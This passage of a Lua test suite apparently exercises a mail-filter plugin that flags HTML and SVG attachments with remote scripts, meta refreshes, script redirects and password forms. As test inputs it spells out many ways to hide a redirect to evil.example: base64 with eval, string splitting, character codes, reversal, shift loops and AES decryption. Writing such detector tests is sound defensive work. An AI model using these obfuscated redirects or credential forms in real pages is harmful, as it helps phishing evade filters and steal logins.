  for i, s in ipairs(symbols) do
    names[i] = s.name:gsub('^ATTACHMENT_', '') .. (s.score and ' ' .. math.floor(s.score) or '')
  end
  return table.concat(names, ', ')
end
expect('symbols and scores', registered({ symbol = 'MY_SYMBOL', score = 7, redirect_score = 4, script_redirect_score = 2 }),
  'REMOTE_SCRIPT_CHECK, MY_SYMBOL 7, META_REFRESH 4, SCRIPT_REDIRECT 2, LOGIN_FORM 5')
expect('symbols: remote scripts off', registered({ detect = { remote_scripts = false } }),
  'REMOTE_SCRIPT_CHECK, META_REFRESH 5, SCRIPT_REDIRECT 3, LOGIN_FORM 5')
expect('symbols: meta refresh off', registered({ detect = { meta_refresh = false } }),
  'REMOTE_SCRIPT_CHECK, REMOTE_SCRIPT 5, SCRIPT_REDIRECT 3, LOGIN_FORM 5')
expect('symbols: one kind of script redirect left', registered({ detect = { script_redirects = false, submitted_forms = false } }),
  'REMOTE_SCRIPT_CHECK, REMOTE_SCRIPT 5, META_REFRESH 5, SCRIPT_REDIRECT 3, LOGIN_FORM 5')
expect('symbols: login pages off', registered({ detect = { login_forms = false }, login_score = 7 }),
  'REMOTE_SCRIPT_CHECK, REMOTE_SCRIPT 5, META_REFRESH 5, SCRIPT_REDIRECT 3')
expect('symbols: score of login pages', registered({ login_score = 7 }),
  'REMOTE_SCRIPT_CHECK, REMOTE_SCRIPT 5, META_REFRESH 5, SCRIPT_REDIRECT 3, LOGIN_FORM 7')
expect('symbols: all script redirects off', registered({ detect = { script_redirects = false, clicked_links = false,
  submitted_forms = false } }), 'REMOTE_SCRIPT_CHECK, REMOTE_SCRIPT 5, META_REFRESH 5, LOGIN_FORM 5')
expect('symbols: add_symbols off', registered({ add_symbols = false }), 'REMOTE_SCRIPT_CHECK')

-- Only the search for gpt_custom
local all_kinds = { { scripts = { '//a.example/' }, source = refresh .. '<script>location="//b.example/"</script>' },
  { svg = svg(1) } }
local function all_results(opts)
  local a, b, c, urls, found = run(all_kinds, opts)
  return table.concat({ a, b, c, urls, found.html1.scripts[1], found.html1.redirects[1] }, ' | ')
end
expect('add_symbols on', all_results({}), 'a.example embedded | evil.example | b.example | ' ..
  'https://a.example/ https://evil.example/x https://b.example/ | //a.example/ | //b.example/')
expect('add_symbols off', all_results({ add_symbols = false }), '- | - | - | ' ..
  'https://a.example/ https://evil.example/x https://b.example/ | //a.example/ | //b.example/')
expect('add_symbols and inject_urls off', all_results({ add_symbols = false, inject_urls = false }),
  '- | - | - | - | //a.example/ | //b.example/')

-- What is searched for: each kind can be turned off without the others
local kinds = {
  remote_scripts = { '<script src="https://evil.example/x"></script>', 1 },
  meta_refresh = { refresh, 2 },
  script_redirects = { '<script>location="https://evil.example/x"</script>', 3, 'redirects' },
  clicked_links = { '<script>a.href="https://evil.example/x";a.click()</script>', 3, 'opened' },
  submitted_forms = { '<form action="https://evil.example/x"></form><script>f.submit()</script>', 3, 'sent' },
  login_forms = { '<form action="https://evil.example/x"><input type="password"></form>', 6, 'logins' },
}
for off in pairs(kinds) do
  for what, case in pairs(kinds) do
    for file, spec in pairs({ html1 = { scripts = {}, source = case[1] }, svg1 = { svg = { tag = 'svg' }, source = case[1] } }) do
      local results = { run({ spec }, { detect = { [off] = false } }) }
      local wanted = what == off and '-' or 'evil.example'
      expect(file .. ', ' .. off .. ' off: ' .. what, results[case[2]], wanted)
      expect(file .. ', ' .. off .. ' off: link of ' .. what, results[4] ~= '-', what ~= off)
      if case[3] then
        expect(file .. ', ' .. off .. ' off: kept ' .. what, #results[5][file][case[3]], what == off and 0 or 1)
      end
    end
  end
end
expect('remote scripts off: parser, page and embedded SVG', table.concat({ run({ { scripts = { '//a.example/' } },
  { svg = svg(2, '//b.example/'), page = { '//c.example/' } } }, { detect = { remote_scripts = false } }) }, ' ', 1, 4), '- - - -')
expect('remote scripts off: nothing kept', #kept_search({ { scripts = { '//a.example/' }, source = page } },
  { detect = { remote_scripts = false } }).html1.scripts, 0)
expect('meta refresh off: parser and page', table.concat({ run({ { scripts = {}, metas = { { 'refresh', '0;url=//a.example/' } } },
  { svg = svg(0), page = {}, page_metas = { { 'refresh', '0;url=//a.example/' } } } }, { detect = { meta_refresh = false } }) },
  ' ', 1, 4), '- - - -')

-- Ways to hide an address: each can be turned off without the others
local aes_code = 'var k=CryptoJS.enc.Utf8.parse("0123456789abcdef"),i=CryptoJS.enc.Hex.parse("000102030405060708090a0b0c0d0e0f");' ..
  'location=CryptoJS.AES.decrypt("dNJNSYYfMpbFp93XNI2N/8gTQ/asjG6qFpNBQ4oa4Ck=",k,{iv:i}).toString(CryptoJS.enc.Utf8)'
local ways = {
  { 'plain', 'location="https://evil.example/"' },
  { 'plain', 'var u="https://evil.example/";location.href=u' },
  { 'plain', 'location="https://evil.example/?id="+id' },
  { 'plain', 'location="https://evil.example/?id=".concat(id)' },
  { 'plain', 'var u="https://evil.example/?id=";u+=id;location=u' },
  { 'base64', 'eval(atob("' .. b64encode('window.location.href="https://evil.example/";') .. '"))' },
  { 'base64', 'location=atob("' .. b64encode('https://evil.example/') .. '")' },
  { 'base64', 'eval(atob(atob("' .. b64encode(b64encode('window.location.href="https://evil.example/";')) .. '")))' },
  { 'base64', 'frame="data:text/html;base64,' .. b64encode('<script>location="https://evil.example/"</script>') .. '"' },
  { 'pieces', 'location="https://"+"evil.example/"' },
  { 'pieces', 'location="https://evil.ex"+"ample/"' },
  { 'pieces', 'var u="https://";u+="evil.example/";location=u' },
  { 'pieces', 'location="https://".concat("evil.example/")' },
  { 'pieces', 'var p="https://";location=p.concat("evil.example/")' },
  { 'pieces', 'location=["https:","","evil.example",""].join("/")' },
  { 'pieces', 'var h="evil.example";location=`https://${h}/`' },
  { 'char_codes', 'location="\\x68\\x74tps://evil.example/"' },
  { 'char_codes', 'location="\\u0068ttps://evil.example/"' },
  { 'char_codes', 'location=unescape("https%3A%2F%2Fevil.example%2F")' },
  { 'char_codes', 'location=String.fromCharCode(' .. ('https://evil.example/'):gsub('.', function(c) return c:byte() .. ',' end)
    :gsub(',$', '') .. ')' },
  { 'list_items', 'var p=["x","https://evil.example/"];location=p[1]' },
  { 'list_items', 'var p=["location","https://evil.example/"];window[p[0]]=p[1]' },
  { 'reversed', 'location="/elpmaxe.live//:sptth".split("").reverse().join("")' },
  { 'reversed', 'location=[..."/elpmaxe.live//:sptth"].reverse().join("")' },
  { 'reversed', 'function r(s){return s.split("").reverse().join("")}location=r("/elpmaxe.live//:sptth")' },
  { 'loops', 'var s="iuuqt;00fwjm/fybnqmf0",o="";for(var i=0;i<s.length;i++)o+=String.fromCharCode(s.charCodeAt(i)-1);location=o' },
  { 'loops', 'function f(s){return s.replace("x","evil")}location=f("https://x.example/")' },
  { 'aes', aes_code },
}
for _, off in ipairs({ 'none', 'base64', 'pieces', 'char_codes', 'list_items', 'reversed', 'loops', 'aes' }) do
  for _, way in ipairs(ways) do
    -- Functions are needed for AES, and to follow a function that writes text backwards
    local is_off = way[1] == off or off == 'loops' and (way[1] == 'aes' or way[2]:find('^function') ~= nil)
    for file, spec in pairs({ HTML = { scripts = {}, source = '<html><script>' .. way[2] .. '</script></html>' },
      SVG = { svg = { tag = 'svg' }, source = '<svg><script>' .. way[2] .. '</script></svg>' } }) do
      expect(file .. ', ' .. off .. ' off: ' .. way[2]:sub(1, 70), script_redirect({ spec }, { detect = { [off] = false } }),
        is_off and '-' or 'evil.example')
    end
  end
end
local hides = { base64 = false, pieces = false, char_codes = false, list_items = false, reversed = false, loops = false, aes = false }
for _, way in ipairs(ways) do
  expect('all ways off: ' .. way[2]:sub(1, 70), script_redirect({ { scripts = {}, source = '<script>' .. way[2] .. '</script>' } },
    { detect = hides }), way[1] == 'plain' and 'evil.example' or '-')
end
expect('base64 off: nothing kept', #kept_search({ { scripts = {}, source = page } }, { detect = { base64 = false } }).html1.blobs, 0)
expect('unknown name in detect is reported', (function()
  load_plugin({ detect = { base46 = false } })
  return #errors
end)(), 1)

expect('not loaded without configuration', load_plugin(nil), nil)
expect('broken ignore list is reported', (function()
  load_plugin({ ignore_hosts = 'nonexistent' })
  return #errors
end)(), 1)

if failures > 0 then
  error(string.format('%d check(s) failed', failures))
end
print('ALL TESTS PASSED')
